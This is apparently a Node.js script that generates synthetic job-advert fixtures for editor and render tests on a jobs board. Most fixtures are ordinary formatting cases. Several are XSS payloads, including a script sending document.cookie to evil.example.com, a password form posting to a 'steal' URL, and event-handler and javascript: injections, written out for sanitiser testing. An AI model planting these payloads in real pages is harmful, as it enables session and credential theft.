// Synthetic job corpus for the two corpus tests (GRE-5 editor round-trip, render sweep), 15 Dec 2026.
// Generated, deterministic, no real person or company data: employers are "Example Employer N", every address is on
// the reserved example.ie / example.co.uk / example.com domains, every person name is a placeholder.
// It covers the SHAPES of the production export (plain text, CRLF, bullet glyphs, <p>/<br>, lists, nested lists,
// tables, nested formatting, headings, links, Word paste markup, entities, unicode, empty, very long, cut at the
// 20,000-char column limit mid-tag, script/style/handler injection) so both tests execute every assertion in CI
// without a production export. It does NOT replace the production run: set EDITOR_CORPUS / RENDER_CORPUS for that.
//
// Usage: node tests/greenjobs_redesign/fixtures/synthetic_corpus/generate.mjs        (rewrites the two JSON files)
//        node tests/greenjobs_redesign/fixtures/synthetic_corpus/generate.mjs --check (exit 1 if they are stale)
import { readFileSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const DIR = dirname(fileURLToPath(import.meta.url));

const P = (s) => `<p>${s}</p>`;
const LOREM = 'The team designs, installs and maintains solar, heat pump and retrofit projects across the region';
const para = (i) => `${LOREM} (block ${i}). Duties include site surveys, reporting and client liaison.`;

/** [shape, description]: one entry per production shape; several variants for the common ones. */
export const SHAPES = [
  ['plain_multiline', 'Retrofit Coordinator\n\nWe are hiring a retrofit coordinator.\nYou will plan works and brief installers.\n\nApply with a CV.'],
  ['plain_single_line', 'Heat pump installer needed for domestic projects in the midlands, full training given, van provided.'],
  ['plain_crlf', 'Energy Assessor\r\n\r\nCarry out BER assessments.\r\nWrite reports for homeowners.\r\n\r\nFull licence required.'],
  ['plain_cr_only', 'Site Manager\rManage subcontractors on site.\rReport weekly to the project lead.'],
  ['plain_bullet_glyphs', 'Responsibilities:\n• Survey homes for insulation\n• Prepare quotes\n• Liaise with grant bodies\n\nRequirements:\n- Full driving licence\n- Two years experience\n* Good written English'],
  ['plain_middot_bullets', 'What you get:\n· 25 days holiday\n· Pension\n· Training budget'],
  ['p_paragraphs', P(para(1)) + P(para(2)) + P('Closing date is in the advert.')],
  ['p_with_br', '<p>Role: Solar PV Designer<br>Location: Cork<br>Salary: competitive</p><p>Send your CV to the hiring team.</p>'],
  ['br_only', 'Graduate Engineer<br><br>Join our renewables team.<br>Mentoring and chartership support.<br><br>Apply now.'],
  ['br_selfclosing', 'Ecologist<br/>Field surveys in season.<br />Desk studies in winter.'],
  ['ul_list', P('Key duties:') + '<ul><li>Design PV arrays</li><li>Produce single line diagrams</li><li>Support installers on site</li></ul>' + P('Benefits follow.')],
  ['ol_list', P('Process:') + '<ol><li>Apply online</li><li>Short phone call</li><li>Site visit</li></ol>'],
  ['nested_lists', '<ul><li>Technical<ul><li>Heat loss calculations</li><li>Radiator sizing</li></ul></li><li>Commercial<ol><li>Quotes</li><li>Follow up</li></ol></li></ul>'],
  ['list_with_p_in_li', '<ul><li><p>Plan the weekly schedule for the crew.</p></li><li><p>Order materials on time.</p></li></ul>'],
  ['table_simple', P('Shift pattern:') + '<table><tr><td>Mon-Thu</td><td>08:00-17:00</td></tr><tr><td>Fri</td><td>08:00-13:00</td></tr></table>'],
  ['table_thead', '<table border="1"><thead><tr><th>Grade</th><th>Pay</th></tr></thead><tbody><tr><td>Junior</td><td>Band 1</td></tr><tr><td>Senior</td><td>Band 3</td></tr></tbody></table><p>Pay reviewed yearly.</p>'],
  ['nested_formatting', '<p><strong>Important:</strong> <em>you must hold a <u>current</u> safe pass</em> and <b><i>manual handling</i></b> certificates.</p><p><strong><em><u>Deeply nested emphasis</u></em></strong> ends here.</p>'],
  ['headings', '<h2>About the role</h2><p>Lead wind farm maintenance planning.</p><h3>About you</h3><p>Electrical background preferred.</p><h4>How to apply</h4><p>Online form.</p>'],
  ['div_soup', '<div><div>Operations Lead</div><div><span>Run the depot and the fleet.</span></div><div><br></div><div>Shift allowance paid.</div></div>'],
  ['font_tags', '<font face="Arial" size="2">Biodiversity Officer</font><br><font color="#333333">Monitor habitats and advise planners.</font>'],
  ['links', '<p>Read about us at <a href="https://www.example.com/about">our site</a> or <a href="mailto:jobs@example.ie">email the team</a>.</p><p>Bare link: https://www.example.com/careers</p>'],
  ['blockquote', '<p>What staff say:</p><blockquote>A great place to learn the trade.</blockquote><p>Join us.</p>'],
  ['word_paste_mso', '<p class="MsoNormal" style="margin-bottom:0cm;line-height:normal"><span style=\'font-size:11.0pt;font-family:"Calibri",sans-serif;mso-fareast-font-family:"Times New Roman"\'>Quantity Surveyor<o:p></o:p></span></p><p class="MsoNormal"><span lang="EN-IE" style="font-size:11.0pt">Prepare cost plans for deep retrofit schemes.<o:p></o:p></span></p><p class="MsoListParagraphCxSpFirst" style="text-indent:-18.0pt;mso-list:l0 level1 lfo1"><span style="font-family:Symbol">·<span style="font:7.0pt \'Times New Roman\'">&nbsp;&nbsp;&nbsp; </span></span>Tender analysis<o:p></o:p></p><p class="MsoListParagraphCxSpLast" style="text-indent:-18.0pt;mso-list:l0 level1 lfo1"><span style="font-family:Symbol">·<span style="font:7.0pt \'Times New Roman\'">&nbsp;&nbsp;&nbsp; </span></span>Valuations<o:p></o:p></p>'],
  ['word_paste_conditional', '<!--[if gte mso 9]><xml><w:WordDocument><w:View>Normal</w:View></w:WordDocument></xml><![endif]--><p class="MsoNormal">Environmental Scientist<o:p></o:p></p><!--[if !supportLists]--><p class="MsoNormal">Groundwater sampling and lab liaison.<o:p></o:p></p><!--[endif]-->'],
  ['word_smart_quotes', '<p>We’re looking for someone who’s “passionate” about net zero – and ready to start…</p>'],
  ['entities', '<p>Salary &euro;40k &ndash; &euro;45k &amp; benefits. Pension 5%&nbsp;matched. It&#8217;s a great role &#x2014; apply today.</p>'],
  ['entities_in_plain', 'Terms & conditions apply. Pay 30k-35k & car. Use < and > carefully: 5 < 6 > 4.'],
  ['literal_tag_text_plain', 'Our IT team writes code such as a <div> container and a <span> tag daily.'],
  ['unicode_irish', P('Oifigeach Fuinnimh – Gaillimh. Tá Gaeilge líofa ina bhuntaiste. Áras, éadáil, óstán, úsáid.')],
  ['unicode_mixed', P('Currency: € and £. Emoji: \u{1F331}\u{2600}\u{FE0F}\u{1F33F}. Chinese: 可再生能源. Arabic: طاقة متجددة. Combining: Zoë. Zero width:​joined. NBSP: here.')],
  ['unicode_plain', 'Sustainability Lead — Éire\n• Reports in Irish and English\n• Travel to Dublin and Belfast \u{1F686}'],
  ['empty', ''],
  ['whitespace_only', '   \n\t  \n'],
  ['empty_tags', '<p></p><p><br></p><div> </div>'],
  ['script_injection', '<p>Wind Technician</p><script>alert(document.cookie)</script><p>Climb and maintain turbines.</p>'],
  ['script_injection_plain', 'Apply now <script>fetch("https://evil.example.com/?c="+document.cookie)</script> before Friday.'],
  ['style_injection', '<style>body{display:none} .x{background:url(javascript:alert(1))}</style><p>Facilities Manager</p><p style="position:fixed;top:0;left:0;width:100%;height:100%;background:red">Overlay attempt.</p>'],
  ['handler_injection', '<p onclick="alert(1)">Click me</p><img src=x onerror="alert(2)"><a href="javascript:alert(3)">Apply</a><svg onload="alert(4)"><circle r="5"/></svg><p>Real text after.</p>'],
  ['iframe_object', '<p>Watch our video:</p><iframe src="https://evil.example.com/frame"></iframe><object data="x.swf"></object><embed src="y.swf"><p>Then apply.</p>'],
  ['form_injection', '<p>Quick apply:</p><form action="https://evil.example.com/steal"><input name="pw" type="password"><button>Send</button></form><p>Or email us.</p>'],
  ['tag_case_attrs', '<P ALIGN="center"><B>Upper case tags</B></P><UL><LI>One</LI><LI>Two</LI></UL>'],
  ['unclosed_tags', '<p>Unclosed paragraph<p>Second one<ul><li>item one<li>item two</ul><b>bold never closed'],
  ['stray_closers', '</div></p>Text after stray closers</span><p>Normal paragraph.</p></b>'],
];

/** Very long descriptions: one under the 20,000-char limit, one cut mid-tag at exactly 20,000 (the column limit). */
function longShapes() {
  let html = '';
  for (let i = 0; html.length < 19000; i++) html += i % 5 === 4 ? `<ul><li>${para(i)}</li><li>Item ${i}b</li></ul>` : P(para(i));
  let cut = '';
  for (let i = 0; cut.length < 20100; i++) cut += P(para(i) + ` See <a href="https://www.example.com/more/${i}">details ${i}</a>.`);
  cut = cut.slice(0, 20000);
  // make sure the cut lands inside an opening <a href=...> tag, like the production row that motivated the test's guard
  const at = cut.lastIndexOf('<a href=');
  cut = cut.slice(0, at + 20);
  let plain = '';
  for (let i = 0; plain.length < 15000; i++) plain += para(i) + (i % 3 === 2 ? '\n\n' : '\n');
  return [['very_long_html', html], ['cut_mid_tag_at_limit', cut], ['very_long_plain', plain.trim()]];
}

export function editorRows() {
  const all = [...SHAPES, ...longShapes()];
  const rows = [];
  all.forEach(([shape, d], i) => {
    const site = i % 2 ? 'uk' : 'ie';
    rows.push({ id: `syn:${String(i + 1).padStart(3, '0')}:${shape}`, site, status: i % 7 === 6 ? 'closed' : 'live', description: d });
  });
  return rows;
}

// ---- render sweep rows: the board SELECT shape of routes/board.js (j.*, employer, employer_norm, logo_key, featured,
// hide_contact, f_*). Salary / date / location variants cover each render path; dates are far enough out that
// "live" stays live for years (the sweep compares against the current date).
const SAL = [
  { sal_min: 35000, sal_max: 42000, currency: 'EUR', period: 'year', sal_text: '' },
  { sal_min: 30000, sal_max: 36000, currency: 'GBP', period: 'year', sal_text: '' },
  { sal_min: 18, sal_max: 22, currency: 'EUR', period: 'hour', sal_text: '€18-22 per hour' },
  { sal_min: 14, sal_max: 16.5, currency: 'GBP', period: 'hour', sal_text: '' },
  { sal_min: 3000, sal_max: 3500, currency: 'EUR', period: 'month', sal_text: '' },
  { sal_min: 650, sal_max: 650, currency: 'GBP', period: 'week', sal_text: '' },
  { sal_min: 220, sal_max: 260, currency: 'EUR', period: 'day', sal_text: '' },
  { sal_min: null, sal_max: 55000, currency: 'GBP', period: 'year', sal_text: 'Up to £55k' },
  { sal_min: 40000, sal_max: null, currency: 'EUR', period: 'year', sal_text: '' },
  { sal_min: null, sal_max: null, currency: null, period: null, sal_text: 'Negotiable' },
  { sal_min: null, sal_max: null, currency: null, period: null, sal_text: '' },
  { sal_min: 45000, sal_max: 60000, currency: 'USD', period: 'year', sal_text: '' },
];
const LOC = ['Cork', 'Dublin 2, Dublin', 'Galway, Co. Galway', 'Belfast', 'Manchester, Greater Manchester', 'Remote', 'Hybrid - Limerick', 'Edinburgh', '', null, 'Tralee, Co. Kerry & surrounding areas'];
const SECTORS = ['["Solar"]', '["Wind","Engineering"]', '["Retrofit"]', '[]', null, '["Ecology","Environmental Consultancy"]'];
const REGIONS = ['["Munster"]', '["Leinster"]', '["London"]', '[]', null];

export function renderRows() {
  const eds = editorRows();
  const rows = [];
  for (let i = 0; i < eds.length; i++) {
    const e = eds[i];
    const s = SAL[i % SAL.length];
    const live = e.status === 'live';
    const month = String(1 + (i % 11)).padStart(2, '0');
    const link = i % 4 === 1;
    rows.push({
      id: e.id, site: e.site, title: i % 9 === 8 ? `Senior Engineer – Éire & UK (${i})` : `Synthetic Role ${i + 1}`,
      location: LOC[i % LOC.length], ...s, summary: i % 3 ? '' : `Synthetic summary for role ${i + 1}.`, description: e.description,
      apply_mode: link ? 'link' : 'email', apply_url: link ? `https://jobs.example.com/apply/${i + 1}` : '',
      status: live ? 'live' : 'closed', posted_at: `2026-${month}-0${1 + (i % 9)}T09:00:00Z`,
      closing_at: live ? (i % 5 === 0 ? null : i % 5 === 1 ? '2099-12-31' : '2099-06-30T17:00:00Z') : `2026-${month}-28`,
      created_at: `2026-${month}-01T08:00:00Z`, updated_at: `2026-${month}-02T08:00:00Z`,
      employer: i % 13 === 12 ? null : `Example Employer ${1 + (i % 17)}`, employer_norm: i % 13 === 12 ? null : `example employer ${1 + (i % 17)}`,
      logo_key: null, featured: i % 10 === 3 ? 1 : 0, hide_contact: i % 8 === 5 ? 1 : 0,
      f_sectors: SECTORS[i % SECTORS.length], f_regions: REGIONS[i % REGIONS.length], f_type: i % 3 === 0 ? 'Full time' : '',
      f_workplace: ['onsite', 'remote', 'hybrid', null][i % 4], f_contract: i % 2 ? '["permanent"]' : null, f_loc: null, f_level: i % 4 === 2 ? 'senior' : '',
      f_agency: i % 11 === 4 ? 1 : 0, f_unverified: 0, f_text: null,
    });
  }
  return rows;
}

const OUT = { 'editor_corpus.json': editorRows, 'render_corpus.json': renderRows };
if (process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1]) {
  const check = process.argv.includes('--check');
  let stale = 0;
  for (const [f, fn] of Object.entries(OUT)) {
    const text = JSON.stringify(fn(), null, 1) + '\n';
    const p = join(DIR, f);
    if (check) { let cur = ''; try { cur = readFileSync(p, 'utf8'); } catch { /* missing */ } if (cur !== text) { stale++; console.error('stale: ' + f); } }
    else { writeFileSync(p, text); console.log(`${f}: ${fn().length} rows`); }
  }
  process.exit(stale ? 1 : 0);
}
